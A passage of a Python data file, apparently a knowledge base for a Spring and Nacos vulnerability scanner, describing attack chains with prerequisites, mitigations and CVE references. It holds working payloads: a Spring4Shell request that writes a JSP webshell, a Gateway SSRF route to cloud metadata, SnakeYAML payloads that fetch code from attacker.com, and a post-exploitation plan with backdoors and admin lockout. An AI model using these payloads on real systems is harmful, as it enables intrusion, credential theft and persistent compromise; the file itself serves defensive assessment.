                "name": "存在基于参数绑定的 Controller",
                "check_type": "component",
                "check_value": "rest_controller",
                "detail_if_met": "检测到 @RestController 或 @Controller，存在参数绑定端点",
                "detail_if_not": "无 Web 端点，攻击面不存在",
            },
        ],
        "exploit_steps": [
            "1. 确认目标使用 Spring + Tomcat + JDK 9+",
            "2. 发送恶意请求修改 Tomcat 日志配置:",
            "   class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20...",
            "3. 修改日志文件后缀为 .jsp: class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp",
            "4. 修改日志目录为 web 目录: class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT",
            "5. 发送任意请求触发日志写入 (JSP Webshell 落地)",
            "6. 访问 Webshell: GET /shell.jsp?pwd=j&cmd=whoami",
        ],
        "exploit_detail": (
            "**漏洞原理**\n\n"
            "Spring 在参数绑定时，通过 `class.module.classLoader` 链可以访问到 Tomcat 的 "
            "`AccessLogValve` 对象，进而修改其属性。攻击者将日志文件的 pattern、suffix、directory "
            "分别修改为 JSP Webshell 内容和 .jsp 后缀，即可将 Webshell 写入 Tomcat web 目录。\n\n"
            "**WAR 部署方式下的利用 (CVE-2022-22965 标准利用)**:\n"
            "```http\n"
            "POST /path HTTP/1.1\n"
            "suffix: %>//\n"
            "c1: Runtime\n"
            "c2: <%\n"
            "DNT: 1\n"
            "Content-Type: application/x-www-form-urlencoded\n\n"
            "class.module.classLoader.resources.context.parent.pipeline.first.pattern="
            "%{c2}i if(\"j\".equals(request.getParameter(\"pwd\"))){"
            "java.io.InputStream in = %{c1}i.getRuntime().exec(request.getParameter(\"cmd\")).getInputStream();"
            "int a = -1; byte[] b = new byte[2048]; "
            "while((a=in.read(b))!=-1){ out.println(new String(b)); } } %{suffix}i"
            "&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp"
            "&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT"
            "&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell"
            "&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="
            "```\n\n"
            "**JAR 部署方式** (当前项目):\n"
            "Fat JAR 方式部署无法直接写入 web 目录，但可通过修改其他配置造成 DoS 或信息泄露。\n"
            "需要注意，即使无法 RCE，此漏洞仍可造成严重破坏。"
        ),
        "mitigation": (
            "1. 升级 Spring Boot: 2.6.6+ 或 2.5.12+\n"
            "2. 升级 Spring Framework: 5.3.18+ 或 5.2.20+\n"
            "3. 降级 JDK: 使用 JDK 8 避免 Module 系统带来的攻击面\n"
            "4. WAF 规则: 拦截包含 `class.module.classLoader` 的请求"
        ),
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2022-22965",
            "https://spring.io/blog/2022/03/31/spring-framework-rce-early-announcement",
        ],
    },

    # ============================================================
    # Chain 5: Gateway SSRF → 内网穿透
    # ============================================================
    {
        "id": "chain-gateway-ssrf",
        "name": "Spring Cloud Gateway SSRF → 内网服务探测与攻击",
        "severity": "MEDIUM",
        "category": "SSRF",
        "description": (
            "Spring Cloud Gateway 作为 API 网关，具备将请求转发到任意后端服务的能力。"
            "如果路由配置允许用户指定目标 URI，攻击者可以利用 SSRF 探测和攻击内网服务。"
        ),
        "prerequisites": [
            {
                "name": "Spring Cloud Gateway 作为网关运行",
                "check_type": "library",
                "check_value": "spring-cloud-gateway",
                "detail_if_met": "应用使用 Spring Cloud Gateway",
                "detail_if_not": "不使用 Gateway，无此风险",
            },
            {
                "name": "存在动态路由或可修改路由配置的能力",
                "check_type": "heuristic",
                "detail_if_met": "若 Actuator Gateway 端点开启或路由配置可通过外部修改，存在 SSRF 风险",
                "detail_if_not": "",
            },
        ],
        "exploit_steps": [
            "1. 创建指向内网服务的路由: POST /actuator/gateway/routes/ssrf",
            '   请求体: {"id":"ssrf","predicates":[{"name":"Path","args":{"_genkey_0":"/ssrf/**"}}],"uri":"http://169.254.169.254/"}',
            "2. 刷新路由: POST /actuator/gateway/refresh",
            "3. 通过网关访问内网服务: GET /ssrf/latest/meta-data/",
            "4. 枚举内网 IP 段和端口，发现更多目标",
        ],
        "exploit_detail": (
            "**SSRF 攻击场景**\n\n"
            "1. **云环境元数据泄露**:\n"
            "   - AWS: `http://169.254.169.254/latest/meta-data/`\n"
            "   - 阿里云: `http://100.100.100.200/latest/meta-data/`\n"
            "   - 腾讯云: `http://metadata.tencentyun.com/latest/meta-data/`\n\n"
            "2. **内网服务探测**:\n"
            "   - Redis: `http://127.0.0.1:6379/` (可配合 CRLF 注入攻击 Redis)\n"
            "   - MySQL: `http://127.0.0.1:3306/`\n"
            "   - 其他 Web 服务: 扫描内网 Web 端口\n\n"
            "3. **攻击 Nacos**: 如果 Nacos 部署在内网 (默认 8848)，可通过 Gateway 转发攻击"
        ),
        "mitigation": (
            "1. 限制路由 URI 的白名单，不允许指向内网地址\n"
            "2. 禁用 Gateway Actuator 端点\n"
            "3. Gateway 前部署 WAF，拦截内网地址的请求"
        ),
        "references": [],
    },

    # ============================================================
    # Chain 6: SnakeYAML 反序列化 RCE
    # ============================================================
    {
        "id": "chain-snakeyaml-rce",
        "name": "SnakeYAML 反序列化远程代码执行",
        "severity": "CRITICAL",
        "category": "RCE",
        "description": (
            "SnakeYAML 在解析 YAML 内容时，支持通过 `!!` 标签实例化任意 Java 类。"
            "攻击者可以构造包含恶意类的 YAML 内容，在反序列化时触发远程代码执行。"
            "Spring Boot 的 application.yaml 解析、Nacos 配置下发等场景均可能触发此漏洞。"
        ),
        "prerequisites": [
            {
                "name": "SnakeYAML 版本 < 2.0",
                "check_type": "cve_match",
                "check_value": "CVE-2022-1471",
                "detail_if_met": "SnakeYAML 存在已知反序列化漏洞",
                "detail_if_not": "SnakeYAML 版本不受影响",
            },
            {
                "name": "应用解析用户可控的 YAML 内容",
                "check_type": "heuristic",
                "detail_if_met": "Spring Boot 自动解析 application.yaml、Nacos 动态配置、或自定义 YAML 解析均可能触发",
                "detail_if_not": "",
            },
        ],
        "exploit_steps": [
            "1. 构造恶意 YAML payload:",
            "   !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ['http://attacker.com/evil.jar']]]]",
            "2. 将恶意 YAML 投递到应用可解析的位置 (配置文件 / HTTP请求体 / Nacos 配置)",
            "3. 应用自动解析 YAML 时触发类加载和代码执行",
        ],
        "exploit_detail": (
            "**SnakeYAML 反序列化 Payload 构造**\n\n"
            "```yaml\n"
            "# 方式一: ScriptEngineManager 加载远程 Jar\n"
            "!!javax.script.ScriptEngineManager [\n"
            "  !!java.net.URLClassLoader [[\n"
            "    !!java.net.URL ['http://attacker.com/evil.jar']\n"
            "  ]]\n"
            "]\n\n"
            "# 方式二: 直接执行命令 (需要特定 Gadget)\n"
            "!!com.sun.rowset.JdbcRowSetImpl\n"
            "  dataSourceName: 'ldap://attacker.com/evil'\n"
            "  autoCommit: true\n"
            "```\n\n"
            "**影响场景**:\n"
            "- Spring Boot 自动解析 application.yaml (需用户可控)\n"
            "- Nacos 配置中心下发 YAML 配置\n"
            "- 接受 YAML 格式的 HTTP 请求体 (@RequestBody + YAML 解析器)\n"
            "- 自定义 YAML 配置文件上传"
        ),
        "mitigation": (
            "1. 升级 SnakeYAML 到 2.0+: `new Yaml(new Constructor(MyClass.class))`\n"
            "2. 使用 SafeConstructor 限制可实例化的类\n"
            "3. 禁止解析用户可控的 YAML 内容"
        ),
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2022-1471",
            "https://security.snyk.io/vuln/SNYK-JAVA-ORGYAML-2806360",
        ],
    },

    # ============================================================
    # Chain 7: 综合攻击链 - Gateway RCE + Nacos 配置劫持
    # ============================================================
    {
        "id": "chain-combined-gateway-nacos",
        "name": "综合攻击链: Gateway SpEL RCE + Nacos 配置劫持 → 深度控制",
        "severity": "CRITICAL",
        "category": "RCE",
        "description": (
            "**高级攻击场景**: 攻击者综合利用 Gateway SpEL RCE 和 Nacos 未授权访问，"
            "实现从代码执行到配置持久化、从单点突破到集群控制的完整攻击链。"
            "此链代表了针对 Spring Cloud Gateway + Nacos 架构的最高风险场景。"
        ),
        "prerequisites": [
            {
                "name": "Gateway SpEL RCE 攻击链可用",
                "check_type": "chain",
                "check_value": "chain-gateway-spel-rce",
                "detail_if_met": "CVE-2022-22947 可利用",
                "detail_if_not": "Gateway RCE 不可用",
            },
            {
                "name": "Nacos 未授权访问攻击链可用",
                "check_type": "chain",
                "check_value": "chain-nacos-unauth",
                "detail_if_met": "Nacos 存在未授权访问",
                "detail_if_not": "Nacos 不可访问或已认证",
            },
        ],
        "exploit_steps": [
            "【阶段1: 入口突破】",
            "1. 利用 CVE-2022-22947 获取 Gateway 服务器 Shell",
            "2. 在服务器上建立持久化后门",
            "",
            "【阶段2: 横向移动】",
            "3. 从环境变量/配置文件中提取 Nacos 服务地址",
            "4. 通过 Gateway 服务器 (内网) 访问 Nacos 控制台",
            "5. 读取所有服务的配置文件，获取数据库密码等凭证",
            "",
            "【阶段3: 深度控制】",
            "6. 篡改 Nacos 配置: 修改数据库连接指向攻击者服务器",
            "7. (可选) 篡改其他微服务的 Gateway 路由配置注入 SpEL",
            "8. 刷新配置触发所有微服务加载恶意配置",
            "",
            "【阶段4: 持久化】",
            "9. 在 Nacos 中创建恶意的服务实例 (伪装成正常服务)",
            "10. 修改 Nacos 用户密码，阻止管理员恢复",
        ],
        "exploit_detail": (
            "**攻击链价值评估**\n\n"
            "这条综合攻击链代表了微服务架构下最危险的攻击场景:\n\n"
            "1. **从单点到集群**: 通过 Gateway 的一个 RCE 漏洞，配合 Nacos 未授权访问，"
            "可以控制整个微服务集群\n\n"
            "2. **配置持久化**: 即使在 Gateway 服务器上的后门被清除，"
            "篡改的 Nacos 配置会持续影响所有服务\n\n"
            "3. **供应链级攻击**: 通过修改 Nacos 中的公共配置 (如 shared-configs)，"
            "可以影响所有订阅该配置的服务\n\n"
            "4. **隐蔽性强**: 配置修改比文件修改更难被发现，"
            "尤其在配置项众多的大型微服务集群中\n\n"
            "**防御优先级**: 此链的两环节都应单独防御，形成纵深防御。"
            "修复任何一个环节即可打断此链。"
        ),
        "mitigation": (
            "**纵深防御策略**:\n"
            "1. 修复 CVE-2022-22947 (升级 SCG 版本)\n"
            "2. 启用 Nacos 认证并配置强密码\n"
            "3. Actuator 端点仅暴露 health, info\n"
            "4. 网络隔离: Gateway 与 Nacos 放在不同安全域\n"
            "5. 审计日志: 记录所有对 Nacos 配置和 Gateway 路由的修改操作"
        ),
        "references": [],
    },
]
